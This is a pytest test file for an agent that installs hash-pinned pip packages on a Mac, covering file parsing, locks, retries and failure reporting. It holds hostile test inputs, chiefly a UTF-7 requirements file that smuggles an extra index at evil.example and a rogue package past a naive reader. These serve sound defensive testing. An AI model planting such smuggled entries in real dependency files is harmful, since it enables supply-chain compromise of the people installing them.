"""Q-269: the Mac run agent provisions its own pinned packages (`scripts/mac_agent.py` (r), (s);
`config/mac_packages.txt`), and the lead's watch shows a failure (`scripts/mac_watch.py`).

No network and no pip: `tests/mac_world.FakePip` stands in for pip and for importlib.metadata (the fake interpreter's
distributions), on the synthetic origin of `tests/mac_world.py`; the real `run_pip` is exercised only with
`subprocess.Popen` replaced, and refuses off the Mac. The cases: already satisfied (no pip); missing, then installed once
with the exact command; a version that differs replaced, nothing else touched; a hash mismatch, a time-out, still short
after a "successful" pip, and a failure after the install -- each refusing the run before it starts, no failure marker;
a file with a line without a digest (or any other form) refused before pip; the file read from origin/master; never
under a held lock; never retried on one wake; the gate when the packages were not checked on the wake; the status and
the watch; the red team's fix round (B-1: pip reads only the judged pins, re-made; a UTF-7, BOM, coding or non-ASCII
file refused; m-1 to m-4, m-7) and its cycle-2 minors (n-1: `mac-provision` reserved, a provisioning lock released
only when its pid is dead, pip's own pid recorded; n-2: the agent's own `installing` mark). Each guard's mutant is in
`tests/mac_agent_mutants.py` (K1 to K36 -- K28 the red team's R6, K34 its R11 -- W12, W13).
"""
from __future__ import annotations

import hashlib
import json
import os
import platform
import re
import subprocess
import sys
import tomllib
from pathlib import Path

import pytest

import mac_world as MW

import run_lock as RL  # noqa: E402  (mac_world put scripts/ on the path)
import worktrees as W  # noqa: E402
import mac_agent as AG  # noqa: E402
import mac_watch as WA  # noqa: E402

pytestmark = pytest.mark.records  # Q-240: reads a records file (scripts/records_scan.py): mac_world's assignments

ROOT = MW.ROOT
RC = MW.load_run_clean()
H1, H2 = "ab" * 32, "cd" * 32
#: the one pip command, written out here (not from the agent's own `pip_argv`, so a change to it is caught)
FLAGS = ["-I", "-m", "pip", "install", "--no-deps", "--only-binary=:all:", "--require-hashes", "--no-input",
         "--disable-pip-version-check", "--index-url", "https://pypi.org/simple/", "-r"]


@pytest.fixture()
def world(tmp_path, monkeypatch):
    w = MW.templated("bare", MW.make_world, tmp_path / "w")
    monkeypatch.setattr(W, "ROOT", w.mac)
    monkeypatch.setattr(RC, "RUNS", w.runs)
    monkeypatch.setattr(RL, "LOCK", w.tmp / "run.lock")
    monkeypatch.setattr(RL, "available_gb", lambda: 8.0)
    yield w
    if w.runs.is_dir():
        for wt in w.runs.iterdir():
            if wt.is_dir() and (wt / ".git").exists():
                subprocess.run(["git", "worktree", "remove", "--force", str(wt)], cwd=w.mac, capture_output=True)


def agent(w: MW.World, fp: MW.FakePip, **kw) -> tuple[AG.Agent, list[str]]:
    said: list[str] = []
    kw.setdefault("sh", lambda argv, timeout: (None, "(not available)"))
    a = AG.Agent(repo=w.mac, runs=w.runs, state=w.state, run_clean=MW.in_process_run_clean(RC), say=said.append,
                 report_dirs=(w.tmp / "none",), installer=fp, version_of=fp.version, **kw)
    return a, said


def origin_file(w: MW.World) -> bytes:
    return subprocess.run(["git", "show", f"master:{AG.PACKAGES_REL}"], cwd=w.origin, capture_output=True,
                          check=True).stdout


def set_file(w: MW.World, body: str) -> None:
    (w.lead / AG.PACKAGES_REL).write_text(body, encoding="utf-8")         # as every file of the world
    MW.git(w.lead, "add", "-A")
    MW.git(w.lead, "commit", "-q", "-m", "packages")
    MW.git(w.lead, "push", "-q", "origin", "master")


def marker(w: MW.World) -> dict:
    return json.loads((w.state / AG.PACKAGES_MARKER).read_text(encoding="utf-8"))


def assert_not_started(w: MW.World, a: AG.Agent) -> None:
    """The run was refused before it started: run_clean never called, no checkout or log, no marker of the run."""
    assert not a.run_clean.calls
    assert not (w.runs / "t-run").exists() and not (w.runs / "t-run.log").exists()
    assert not list(w.state.glob("t-run.*")) and not RL.LOCK.exists()
    assert w.mac_refs_on_origin() == []


# ------------------------------------------------------------------------------------------------- the file

def test_the_committed_file_pins_the_kernels_versions_with_their_digests():
    from extended import topstep_kernel as KN
    text = MW.PACKAGES_FILE.read_text(encoding="utf-8")
    pins = AG.parse_packages(text)
    kernel = {n: pins[n] for n in ("numba", "llvmlite")}                   # Q-278: the parity packages are beside them
    assert {n: v for n, (v, _) in kernel.items()} == {"numba": KN.NUMBA_VERSION, "llvmlite": KN.LLVMLITE_VERSION}
    assert all(len(h) >= 1 and all(re.fullmatch(r"[0-9a-f]{64}", x) for x in h) for _, h in pins.values())
    fast = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))["project"]["optional-dependencies"]["fast"]
    assert sorted(fast) == sorted(f"{n}=={v}" for n, (v, _) in kernel.items())
    for url in ("https://pypi.org/pypi/numba/0.68.1/json", "https://pypi.org/pypi/llvmlite/0.50.0/json"):
        assert url in text                                         # the source of every digest, cited
    assert re.search(r"read with curl from the JSON API on \d{4}-\d{2}-\d{2}", text)
    for wheel in ("numba-0.68.1-cp312-cp312-macosx_12_0_arm64.whl", "llvmlite-0.50.0-cp312-cp312-macosx_12_0_arm64.whl"):
        assert wheel in text
    assert "ASSUMED to be arm64" in text and "platform.machine()" in text      # m-4: an assumption, said so
    assert AG.parse_packages(MW.PACKAGES_FILE.read_bytes()) == pins             # plain ASCII, as bytes too


PARITY_PINS = {"pytest": "9.1.1", "pluggy": "1.6.0", "iniconfig": "2.3.0", "packaging": "26.3", "pygments": "2.21.0",
               "pytest-xdist": "3.6.1", "execnet": "2.1.2"}


def test_the_file_still_parses_under_the_agents_rules_and_pins_the_parity_packages(tmp_path):
    """Q-278: the whole file parses (plain ASCII, name==version with sha256 digests, nothing else) and carries the
    parity check's pytest and pytest-xdist with every runtime dependency, each one hash, a pure-Python wheel, its
    PyPI JSON source cited -- and the agent's rendering of the pins (what pip is given) holds every one."""
    data = MW.PACKAGES_FILE.read_bytes()
    pins = AG.parse_packages(data)
    assert {n: pins[n][0] for n in PARITY_PINS} == PARITY_PINS
    assert all(len(pins[n][1]) == 1 for n in PARITY_PINS)
    text = data.decode("ascii")
    for n, v in PARITY_PINS.items():
        assert f"https://pypi.org/pypi/{n}/{v}/json" in text, n
        assert f"{n.replace('-', '_')}-{v}-py3-none-any.whl" in text, n
    rendered = AG.render_pins(pins).decode("ascii")
    assert all(f"{n}=={v} --hash=sha256:{pins[n][1][0]}" in rendered for n, v in PARITY_PINS.items())
    assert "--index-url" not in rendered and "http" not in rendered
    for bad, why in ((data + b"pytest==9.1.1 --hash=sha256:" + b"0" * 64 + b"\n", "pinned twice"),
                     (data + b"zzz==1.0\n", "not `name==version")):       # the positive controls: the parse can refuse
        with pytest.raises(AG.PackageFileError, match=why):
            AG.parse_packages(bad)


def test_the_pins_cover_the_parity_packages_runtime_dependencies_for_the_mac():
    """The agent installs with --no-deps: every dependency pytest and pytest-xdist declare for darwin and Python 3.12
    (extras and the win32 and old-Python markers aside) must be a pin of its own, at a version that satisfies it, and
    at the version this machine has installed."""
    import importlib.metadata as md
    from packaging.markers import Marker
    from packaging.requirements import Requirement
    pins = AG.parse_packages(MW.PACKAGES_FILE.read_bytes())
    env = {"sys_platform": "darwin", "platform_system": "Darwin", "python_version": "3.12", "extra": "",
           "python_full_version": "3.12.0", "os_name": "posix", "platform_machine": "arm64"}
    todo, seen = ["pytest", "pytest-xdist"], set()
    while todo:
        name = AG.canonical(todo.pop())
        if name in seen:
            continue
        seen.add(name)
        assert name in pins, f"{name} is needed on the Mac and not pinned"
        assert pins[name][0] == md.version(name), f"{name}: pinned {pins[name][0]}, installed {md.version(name)}"
        for r in md.requires(name) or []:
            req = Requirement(r)
            if req.marker is not None and not req.marker.evaluate(env):
                continue
            assert req.specifier.contains(pins[AG.canonical(req.name)][0], prereleases=True), r
            todo.append(req.name)
    assert {"pytest", "pytest-xdist", "execnet", "pluggy", "iniconfig", "packaging", "pygments"} <= seen
    assert Marker('sys_platform == "win32"').evaluate(env) is False        # the control: colorama is rightly absent


def test_the_operator_setup_names_the_file_as_the_agents_own():
    text = (ROOT / "docs" / "OPERATOR_SETUP.md").read_text(encoding="utf-8")
    item = text[text.index("## Item 12"):text.index("## Item 13")]
    assert AG.PACKAGES_REL in item and "numba" in item and "nothing" in item


def test_a_good_file_with_continuations_and_several_digests_parses():
    pins = AG.parse_packages(f"# a comment\n\nNumba==0.68.1 \\\n    --hash=sha256:{H1} \\\n    --hash=sha256:{H2}\n"
                             f"llvm_lite==0.50.0 --hash=sha256:{H2}\r\n")
    assert pins == {"numba": ("0.68.1", (H1, H2)), "llvm-lite": ("0.50.0", (H2,))}


@pytest.mark.parametrize("body", [
    "numba==0.68.1\n",                                                     # no digest
    f"numba==0.68.1 \\\n    --hash=sha256:{H1}\nllvmlite==0.50.0\n",       # one line without a digest
    f"numba==0.68.1 --hash=md5:{H1[:32]}\n",
    f"numba==0.68.1 --hash=sha256:{H1[:40]}\n",
    f"numba==0.68.1 --hash=sha256:{H1.upper()}\n",
    f"--index-url https://elsewhere.example/simple\nnumba==0.68.1 --hash=sha256:{H1}\n",
    f"--extra-index-url https://elsewhere.example/simple\nnumba==0.68.1 --hash=sha256:{H1}\n",
    f"-i https://elsewhere.example/simple\nnumba==0.68.1 --hash=sha256:{H1}\n",
    f"--find-links /tmp/wheels\nnumba==0.68.1 --hash=sha256:{H1}\n",
    f"-r other.txt\nnumba==0.68.1 --hash=sha256:{H1}\n",
    f"-e git+https://elsewhere.example/numba.git#egg=numba --hash=sha256:{H1}\n",
    f"https://elsewhere.example/numba-0.68.1.whl --hash=sha256:{H1}\n",
    f"numba>=0.68.1 --hash=sha256:{H1}\n",
    f"numba[extra]==0.68.1 --hash=sha256:{H1}\n",
    f"numba==0.68.1 --hash=sha256:{H1} ; sys_platform == 'darwin'\n",
    f"numba==0.68.1 --hash=sha256:{H1} # inline\n",
    f"numba==${{V}} --hash=sha256:{H1}\n",
    f"numba==0.68.1 --hash=sha256:{H1} --no-binary=:all:\n",
    f"numba==0.68.1 --hash=sha256:{H1}\nNumba==0.68.1 --hash=sha256:{H2}\n",   # pinned twice
    f"numba==0.68.1 \\\n# a comment inside\n    --hash=sha256:{H1}\n",
    "numba==0.68.1 \\",                                                    # a continuation past the end
    "# nothing pinned\n\n",
    # Q-269 B-1: anything pip would decode otherwise than the agent reads it, refused whole
    f"﻿numba==0.68.1 --hash=sha256:{H1}\n",                           # a UTF-8 byte-order mark
    f"# -*- coding: latin-1 -*-\nnumba==0.68.1 --hash=sha256:{H1}\n",       # a PEP 263 declaration
    f"# vim: set fileencoding=ascii :\nnumba==0.68.1 --hash=sha256:{H1}\n",
    f"numba==0.68.1 --hash=sha256:{H1}\n# coding=utf-8 (not on the first two lines: refused all the same)\n",
    f"# café\nnumba==0.68.1 --hash=sha256:{H1}\n",                     # a non-ASCII byte in a comment
    f"# a form feed \x0c here\nnumba==0.68.1 --hash=sha256:{H1}\n",          # a control character
])
def test_a_malformed_file_is_refused_whole(body):
    with pytest.raises(AG.PackageFileError):
        AG.parse_packages(body)


@pytest.mark.parametrize("bom", [b"\xff\xfe", b"\xfe\xff", b"\xef\xbb\xbf"])
def test_a_file_with_any_byte_order_mark_is_refused_as_bytes(bom):
    with pytest.raises(AG.PackageFileError, match="byte-order mark"):
        AG.parse_packages(bom + MW.PACKAGES_FILE.read_bytes())


#: the red team's file (Q-269 B-1): in UTF-8 two comment lines before the committed pins; pip, decoding by the
#: declaration, reads an extra index and a third hash-pinned package out of the second "comment"
UTF7 = ("# -*- coding: utf-7 -*-\n# reviewed +AAo---extra-index-url https://evil.example/simple+AAo-evilpkg==1.0 "
        "--hash=sha256:" + "e" * 64 + "\n")


def test_the_red_teams_utf7_file_is_refused_before_pip(world):
    body = UTF7 + MW.PACKAGES_FILE.read_text(encoding="utf-8")
    options, reqs = MW.pip_read(body.encode("ascii"))               # the attack is real in pip's reading
    assert options == ["--extra-index-url https://evil.example/simple"]
    assert {n for n, _, _ in reqs} == {"evilpkg", *MW.file_pins()}
    with pytest.raises(AG.PackageFileError, match="coding"):
        AG.parse_packages(body.encode("ascii"))
    set_file(world, body)
    world.assign([world.entry()])
    fp = MW.FakePip({})
    a, said = agent(world, fp)
    assert a.wake() == AG.PACKAGES, said
    assert fp.calls == [] and fp.added == [] and fp.options == []
    assert_not_started(world, a)
    assert marker(world)["state"] == "refused" and "coding" in marker(world)["reason"]


def test_pip_reads_only_the_judged_pins_whatever_the_file_holds(world):
    """B-1's second line: even a file the parser accepts reaches pip only as its pins re-made -- its comments, its
    layout and its bytes never do (a mutant handing pip the file's own bytes fails here and in the install test)."""
    body = "# a comment pip never sees\n\n" + MW.PACKAGES_FILE.read_text(encoding="utf-8").replace(" \\\n    ", " ")
    set_file(world, body)
    world.assign([])
    fp = MW.FakePip({})
    a, said = agent(world, fp)
    assert a.wake() == AG.OK, said
    data = fp.calls[0][2]
    assert data == MW.rendered() and b"#" not in data and data.isascii()
    assert MW.pip_read(data) == ([], sorted(MW.pip_read(MW.PACKAGES_FILE.read_bytes())[1]))


# --------------------------------------------------------------------------------------- (r) the provisioning

def test_already_satisfied_calls_no_pip(world):
    world.assign([world.entry()])
    fp = MW.satisfied_pip()
    a, said = agent(world, fp)
    assert a.wake() == AG.OK, said
    assert fp.calls == [] and [c[1] for c in a.run_clean.calls] == ["t-run"]
    assert a.provision_calls == 1 and marker(world)["state"] == "satisfied"
    assert world.status()["packages"]["state"] == "satisfied"


def test_missing_packages_are_installed_once_with_the_exact_command_then_the_run(world):
    world.assign([world.entry()])
    fp = MW.FakePip({"numpy": "2.5.2"})
    a, said = agent(world, fp)
    inner, seen = a.run_clean, []

    def run_clean(args):                                            # how many pip calls when the run starts
        seen.append(len(fp.calls))
        return inner(args)

    run_clean.calls = inner.calls                                   # type: ignore[attr-defined]
    a.run_clean = run_clean
    assert a.wake() == AG.OK, said
    assert len(fp.calls) == 1
    argv, timeout, data, cwd = fp.calls[0]
    assert argv[:-1] == [sys.executable, *FLAGS] and Path(argv[-1]).parent == world.state / "tmp"
    assert cwd == world.state / "tmp"                               # m-1: not the repository
    assert data == MW.rendered(origin_file(world))                  # B-1: the judged pins re-made, never the file
    assert data != origin_file(world) and MW.pip_read(data)[0] == []
    assert timeout == AG.PIP_TIMEOUT_S and 0 < timeout <= 3600
    assert sorted(fp.added) == sorted(MW.file_pins())                # nothing outside the file (--no-deps)
    assert fp.installed["numpy"] == "2.5.2"
    m = marker(world)
    assert m["state"] == "installed" and m["pip_exit"] == 0 and m["short_after"] == [] and len(m["short"]) == len(MW.file_pins())
    assert m["forced"] == [] and m["pip_file_sha256"] == hashlib.sha256(data).hexdigest()
    assert m["machine"] == platform.machine() and world.status()["packages"]["machine"] == platform.machine()
    assert world.status()["packages"]["state"] == "installed"
    assert any(s.startswith("mac_agent: PACKAGES INSTALLED") for s in said)
    assert [c[1] for c in a.run_clean.calls] == ["t-run"] and seen == [1]             # pip before the run


def test_a_version_that_differs_is_replaced_and_no_other_package_touched(world):
    world.assign([])
    others = {"numpy": "2.5.2", "pandas": "3.0.5", "scipy": "1.18.1"}
    fp = MW.FakePip({**{k: v for k, v in MW.file_pins().items() if k != "numba"}, "numba": "0.60.0", **others})
    a, said = agent(world, fp)
    assert a.wake() == AG.OK, said
    assert len(fp.calls) == 1 and fp.installed["numba"] == MW.file_pins()["numba"]
    assert {k: fp.installed[k] for k in others} == others and set(fp.added) <= set(MW.file_pins())
    assert marker(world)["short"] == [f"numba 0.60.0 (pinned {MW.file_pins()['numba']})"]
    assert fp.added == ["numba"] and fp.calls[0][2] == MW.rendered(names={"numba"})     # the short pin alone
    assert "--force-reinstall" not in fp.calls[0][0]


@pytest.mark.parametrize("mode,words", [("mismatch", "a hash mismatch"), ("timeout", "pip did not finish"),
                                        ("noop", "still short after it"), ("late", "pip exited 1")])
def test_a_failed_install_refuses_the_run_before_it_starts(world, mode, words):
    world.assign([world.entry()])
    fp = MW.FakePip({}, mode=mode)
    a, said = agent(world, fp)
    assert a.wake() == AG.PACKAGES, said
    assert len(fp.calls) == 1                                       # never retried on one wake
    assert_not_started(world, a)
    m = marker(world)
    assert m["state"] == "failed" and words in m["reason"], m
    st = world.status()
    assert st["state"] == "blocked" and "pinned packages" in st["reason"] and "REFUSED to start t-run" in st["reason"]
    assert st["packages"]["state"] == "failed" and st["failed_markers"] == []
    if mode == "timeout":
        assert "timed out" in m["reason"]


def test_a_hash_mismatch_is_named_in_the_status(world):
    world.assign([world.entry()])
    fp = MW.FakePip({}, mode="mismatch")
    a, said = agent(world, fp)
    assert a.wake() == AG.PACKAGES
    pk = world.status()["packages"]
    assert "hash mismatch" in pk["reason"] and pk["pip_exit"] == 1
    assert any("DO NOT MATCH THE HASHES" in x for x in pk["pip_tail"])


def test_no_retry_on_one_wake_and_one_try_at_the_next(world):
    world.assign([world.entry()])
    fp = MW.FakePip({}, mode="mismatch")
    a, said = agent(world, fp)
    assert a.wake() == AG.PACKAGES and len(fp.calls) == 1
    a2, said2 = agent(world, fp)
    assert a2.wake() == AG.PACKAGES and len(fp.calls) == 2
    fp.mode = "ok"                                                  # the network came back
    a3, said3 = agent(world, fp)
    assert a3.wake() == AG.OK and len(fp.calls) == 3 and [c[1] for c in a3.run_clean.calls] == ["t-run"]


@pytest.mark.parametrize("have", ["none", "all"])
def test_a_hashless_line_is_refused_before_pip_and_refuses_the_run(world, have):
    pins = MW.file_pins()
    set_file(world, f"numba=={pins['numba']}\nllvmlite=={pins['llvmlite']} --hash=sha256:{H1}\n")
    world.assign([world.entry()])
    fp = MW.FakePip({} if have == "none" else pins)
    a, said = agent(world, fp)
    assert a.wake() == AG.PACKAGES, said
    assert fp.calls == [] and fp.added == []
    assert_not_started(world, a)
    m = marker(world)
    assert m["state"] == "refused" and "pip is not called" in m["reason"] and "line 1" in m["reason"]
    assert world.status()["packages"]["state"] == "refused"


def test_a_missing_file_is_refused(world):
    (world.lead / AG.PACKAGES_REL).unlink()
    world.assign([world.entry()])
    fp = MW.satisfied_pip()
    a, said = agent(world, fp)
    assert a.wake() == AG.PACKAGES and fp.calls == []
    assert marker(world)["state"] == "refused" and "has no config/mac_packages.txt" in marker(world)["reason"]
    assert_not_started(world, a)


def test_the_file_is_read_from_origin_master_not_the_local_tree(world):
    world.assign([])
    MW.git(world.mac, "pull", "-q", "--ff-only", "origin", "master")
    (world.mac / AG.PACKAGES_REL).write_text("numba==0.68.1\n", encoding="utf-8")     # a local commit, never read
    MW.git(world.mac, "-c", "user.email=t@example.invalid", "-c", "user.name=t", "commit", "-q", "-am", "local")
    fp = MW.FakePip({})
    a, said = agent(world, fp, update=False)
    assert a.wake() == AG.OK, said
    assert len(fp.calls) == 1 and fp.calls[0][2] == MW.rendered(origin_file(world))
    assert marker(world)["state"] == "installed"


def test_never_installs_under_a_held_lock(world):
    world.assign([world.entry()])
    RL.LOCK.write_text(json.dumps({"job": "other", "holder": "someone else", "pid": os.getpid(),
                                   "expected_end": "2000-01-01T00:00:00+00:00"}), encoding="utf-8")
    fp = MW.FakePip({})
    a, said = agent(world, fp)
    assert a.wake() == AG.HELD, said
    assert fp.calls == [] and a.provision_calls == 0 and not (world.state / AG.PACKAGES_MARKER).exists()
    # the provisioning's own look: called with the lock held, it installs nothing
    a2, said2 = agent(world, fp)
    assert a2.provision() is None and fp.calls == [] and not (world.state / AG.PACKAGES_MARKER).exists()
    assert any("not checked: the run lock is held" in s for s in said2)


def test_another_interpreter_is_refused(world):
    world.assign([world.entry()])
    fp = MW.FakePip({})
    a, said = agent(world, fp, python=sys.executable + "-other")
    assert a.wake() == AG.PACKAGES and fp.calls == []
    assert marker(world)["state"] == "refused" and "not the agent's own" in marker(world)["reason"]


# ---------------------------------------------------------------------------- the fix round's m-2, m-3, m-7

def test_pip_runs_under_the_agents_own_lock_and_no_run_starts_during_it(world):
    """m-2: the run lock is the agent's own take (`mac-provision`, its pid) for the whole pip call; a run tried
    during it is refused (the lock held); released after, and the assigned run starts."""
    world.assign([world.entry()])
    fp = MW.FakePip({})
    a, said = agent(world, fp)
    seen: list = []

    def during() -> None:
        lock = RL.read()
        seen.append(lock)
        seen.append(a.start(a.assignments().runs[0]))

    fp.during = during
    assert a.wake() == AG.OK, said
    lock, rc = seen
    assert lock is not None and lock["job"] == AG.PROVISION_JOB and lock["holder"] == a.own_holder
    assert lock["pid"] == os.getpid() and rc == AG.HELD
    assert [c[1] for c in a.run_clean.calls] == ["t-run"] and not RL.LOCK.exists()


def test_a_lock_that_cannot_be_taken_installs_nothing_and_starts_nothing(world, monkeypatch):
    world.assign([world.entry()])
    fp = MW.FakePip({})
    a, said = agent(world, fp)
    monkeypatch.setattr(a, "take_provision_lock", lambda: False)
    assert a.wake() == AG.PACKAGES and fp.calls == [] and not a.run_clean.calls


def test_after_a_failed_install_the_next_try_is_forced_for_its_pins(world):
    """m-3: an install that failed (here a mismatch, after which the versions read right -- what an interrupted
    install can leave) is redone at the next wake with --force-reinstall for the pins it was for, whatever version
    reads; once installed, a later wake calls no pip."""
    world.assign([])
    fp = MW.FakePip({k: v for k, v in MW.file_pins().items() if k != "numba"}, mode="mismatch")
    a, said = agent(world, fp)
    a.wake()
    assert marker(world)["state"] == "failed" and marker(world)["short_names"] == ["numba"]
    fp.installed.update(MW.file_pins())                             # the versions now read as pinned
    fp.mode = "ok"
    a2, said2 = agent(world, fp)
    assert a2.wake() == AG.OK, said2
    argv, _, data, _ = fp.calls[1]
    assert argv[:-1] == [sys.executable, *FLAGS[:-1], "--force-reinstall", "-r"]
    assert data == MW.rendered(names={"numba"})                      # the short pin alone
    m = marker(world)
    assert m["state"] == "installed" and m["forced"] == ["numba"] and "failed" in m["after_failure"]
    a3, said3 = agent(world, fp)
    assert a3.wake() == AG.OK and len(fp.calls) == 2 and marker(world)["state"] == "satisfied"


def test_an_install_interrupted_with_its_lock_is_released_and_forced(world):
    """m-2/m-3: a wake that died inside pip left its provisioning lock and an `installing` marker; the next wake
    releases that lock (recorded), never buries it as a run, and reinstalls those pins by force."""
    world.assign([world.entry()])
    fp = MW.satisfied_pip()
    a, said = agent(world, fp)
    RL.LOCK.write_text(json.dumps({"job": AG.PROVISION_JOB, "task": "Q-269", "holder": a.own_holder, "pid": None,
                                   "start": "2026-12-05T00:00:00+00:00",
                                   "expected_end": "2026-12-05T00:30:00+00:00"}), encoding="utf-8")
    world.state.mkdir(parents=True, exist_ok=True)
    (world.state / AG.PACKAGES_MARKER).write_text(json.dumps({"state": "installing", "short_names": ["numba"],
                                                              "when": "2026-12-05T00:00:00+00:00"}), encoding="utf-8")
    assert a.wake() == AG.OK, said
    rel = [json.loads(x) for x in (world.state / "lock-releases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert [r["job"] for r in rel] == [AG.PROVISION_JOB]
    assert not (world.state / f"{AG.PROVISION_JOB}.failed").exists()
    assert len(fp.calls) == 1 and "--force-reinstall" in fp.calls[0][0]
    assert fp.calls[0][2] == MW.rendered(names={"numba"}) and marker(world)["state"] == "installed"
    assert [c[1] for c in a.run_clean.calls] == ["t-run"]


def test_another_holders_provisioning_lock_is_never_released(world):
    world.assign([world.entry()])
    fp = MW.satisfied_pip()
    lock = {"job": AG.PROVISION_JOB, "holder": "mac_agent (another-host)", "pid": os.getpid(),
            "expected_end": "2000-01-01T00:00:00+00:00"}
    RL.LOCK.write_text(json.dumps(lock), encoding="utf-8")
    a, said = agent(world, fp)
    assert a.wake() == AG.HELD and json.loads(RL.LOCK.read_text(encoding="utf-8")) == lock and fp.calls == []


# ---------------------------------------------------------------------------- the cycle-2 minors n-1, n-2

def test_a_run_named_mac_provision_is_refused_by_the_schema(world):
    """n-1: no run may take the provisioning lock's job name, so a run's lock is never read as a leftover of pip."""
    assert AG.PROVISION_JOB == "mac-provision" and AG.PROVISION_JOB in AG.MA.RESERVED_NAMES
    doc = {"version": 1, "about": "x", "runs": [world.entry(name="mac-provision")], "failures_acknowledged": []}
    with pytest.raises(AG.MA.AssignmentError, match="reserved"):
        AG.MA.parse(json.dumps(doc))
    world.assign([world.entry(name="mac-provision")])
    fp = MW.satisfied_pip()
    a, said = agent(world, fp)
    assert a.wake() == AG.BAD and not a.run_clean.calls and not RL.LOCK.exists()
    assert any("reserved" in s for s in said), said


def _provision_lock(a: AG.Agent, **kw) -> dict:
    lock = {"job": AG.PROVISION_JOB, "task": "Q-269", "holder": a.own_holder, "pid": None,
            "start": "2026-12-05T00:00:00+00:00", "expected_end": "2026-12-05T00:30:00+00:00", **kw}
    RL.LOCK.write_text(json.dumps(lock), encoding="utf-8")
    return lock


def test_a_provisioning_lock_whose_pid_lives_is_never_released(world):
    """n-1: a pip that outlived its wake (its pid alive, recorded in the lock) keeps the lock held: nothing is
    released, nothing installed, nothing started."""
    world.assign([world.entry()])
    fp = MW.FakePip({})
    a, said = agent(world, fp)
    lock = _provision_lock(a, pid=os.getpid())                     # a live process
    assert a.wake() == AG.HELD, said
    assert json.loads(RL.LOCK.read_text(encoding="utf-8")) == lock
    assert not (world.state / "lock-releases.jsonl").exists() and fp.calls == [] and not a.run_clean.calls
    assert any("still alive" in s for s in said), said


def test_only_the_agents_own_dead_provisioning_lock_is_stale(world):
    """n-1: job, task, holder and a dead pid, each required."""
    a, said = agent(world, MW.satisfied_pip())
    base = {"job": AG.PROVISION_JOB, "task": "Q-269", "holder": a.own_holder, "pid": None}
    assert a.stale_provision_lock(base)
    assert not a.stale_provision_lock(None)
    assert not a.stale_provision_lock({**base, "job": "t-run"})
    assert not a.stale_provision_lock({**base, "task": "Q-229"})
    assert not a.stale_provision_lock({**base, "holder": "mac_agent (another-host)"})
    assert not a.stale_provision_lock({**base, "pid": os.getpid()})


def test_pips_own_pid_is_recorded_in_the_lock_and_the_marker(world):
    """n-1: once pip runs, the lock and the marker carry pip's pid (not the agent's), so a pip that outlives the
    agent keeps the lock held."""
    world.assign([])
    fp = MW.FakePip({})
    fp.pid = 424242
    seen: list[tuple] = []
    fp.during = lambda: seen.append((RL.read()["pid"], marker(world)["state"], marker(world)["pip_pid"]))
    a, said = agent(world, fp)
    assert a.wake() == AG.OK, said
    assert seen == [(424242, "installing", 424242)]
    assert marker(world)["pip_pid"] == 424242 and marker(world)["state"] == "installed" and not RL.LOCK.exists()


def test_an_install_stopped_inside_pip_leaves_its_own_mark_and_the_next_wake_forces(world):
    """n-2: the fake stops the wake inside pip after installing (KeyboardInterrupt); the `installing` mark is the
    agent's own (no marker written by hand), the lock is released on the way out, and the next wake -- whose
    versions read right -- reinstalls those pins by force."""
    world.assign([])
    fp = MW.FakePip({}, mode="interrupt")
    seen: list[str] = []
    fp.during = lambda: seen.append(marker(world)["state"])
    a, said = agent(world, fp)
    with pytest.raises(KeyboardInterrupt):
        a.wake()
    assert seen == ["installing"] and marker(world)["state"] == "installing"
    assert marker(world)["short_names"] == sorted(MW.file_pins()) and not RL.LOCK.exists()
    assert fp.installed == MW.file_pins()                            # installed before the stop: versions read right
    fp2 = MW.FakePip(dict(fp.installed))
    a2, said2 = agent(world, fp2)
    assert a2.wake() == AG.OK, said2
    assert len(fp2.calls) == 1 and "--force-reinstall" in fp2.calls[0][0]
    assert fp2.calls[0][2] == MW.rendered() and marker(world)["state"] == "installed"
    assert marker(world)["forced"] == sorted(MW.file_pins())


def test_each_wake_starts_without_the_last_wakes_outcome(world, monkeypatch):
    """m-7: one agent woken twice; the second wake's lock is held at its start (no check) and released before the
    run would start: the run is refused "not checked on this wake", never let through on the first wake's outcome."""
    world.assign([])
    fp = MW.satisfied_pip()
    a, said = agent(world, fp)
    assert a.wake() == AG.OK and a.packages["state"] == "satisfied"
    world.assign([world.entry()])
    RL.LOCK.write_text(json.dumps({"job": "other", "holder": "someone else", "pid": os.getpid(),
                                   "expected_end": "2000-01-01T00:00:00+00:00"}), encoding="utf-8")
    real = a.assignments

    def released_then_read():
        if RL.LOCK.exists():
            RL.LOCK.unlink()
        return real()

    monkeypatch.setattr(a, "assignments", released_then_read)
    assert a.wake() == AG.PACKAGES and not a.run_clean.calls
    assert any("not checked on this wake" in s for s in said)


# ----------------------------------------------------------------------------- (s) the gate before a run

def _book(a: AG.Agent):
    a.git("fetch", "--quiet", "origin")
    return a.assignments()


def test_a_run_is_refused_when_the_packages_were_not_checked_on_this_wake(world):
    world.assign([world.entry()])
    fp = MW.satisfied_pip()
    a, said = agent(world, fp)
    run = _book(a).runs[0]
    assert a.start(run) == AG.PACKAGES and not a.run_clean.calls
    assert any("not checked on this wake" in s for s in said)


def test_a_run_is_refused_when_a_package_went_short_after_the_check(world):
    world.assign([world.entry()])
    fp = MW.satisfied_pip()
    a, said = agent(world, fp)
    run = _book(a).runs[0]
    assert a.provision()["state"] == "satisfied"
    del fp.installed["numba"]
    assert a.start(run) == AG.PACKAGES and not a.run_clean.calls
    assert any("short now" in s and "numba missing" in s for s in said)


def test_a_recheck_or_an_unpushed_branch_is_not_held_by_the_packages():
    """(s) holds only `start`: the recheck (l) and the unpushed branch (n) start no run and call no gate."""
    src = (ROOT / "scripts" / "mac_agent.py").read_text(encoding="utf-8")
    assert src.count("self.packages_short()") == 1
    start = src[src.index("    def start(self, run: MA.Run) -> int:"):src.index("    def _run_and_publish(")]
    assert "self.packages_short()" in start


# ------------------------------------------------------------------------------------- the real pip, stood in

class _Popen:
    """subprocess.Popen stood in for: records each start; `communicate` answers by `plan` (an output, or an
    exception class raised at the first wait)."""
    started: list[dict] = []
    plan: object = "ok out"

    def __init__(self, argv, **kw):
        self.argv, self.kw, self.pid, self.returncode, self.killed, self.waits = argv, kw, 31337, None, False, 0
        _Popen.started.append({"argv": argv, "popen": self, **kw})

    def communicate(self, timeout=None):
        self.waits += 1
        if self.waits == 1 and isinstance(_Popen.plan, type):
            if _Popen.plan is subprocess.TimeoutExpired:
                raise subprocess.TimeoutExpired(self.argv, timeout)
            raise _Popen.plan("a planted stop")
        self.returncode = -9 if self.killed else 0
        return (_Popen.plan if isinstance(_Popen.plan, str) else ""), None

    def kill(self):
        self.killed = True


@pytest.fixture()
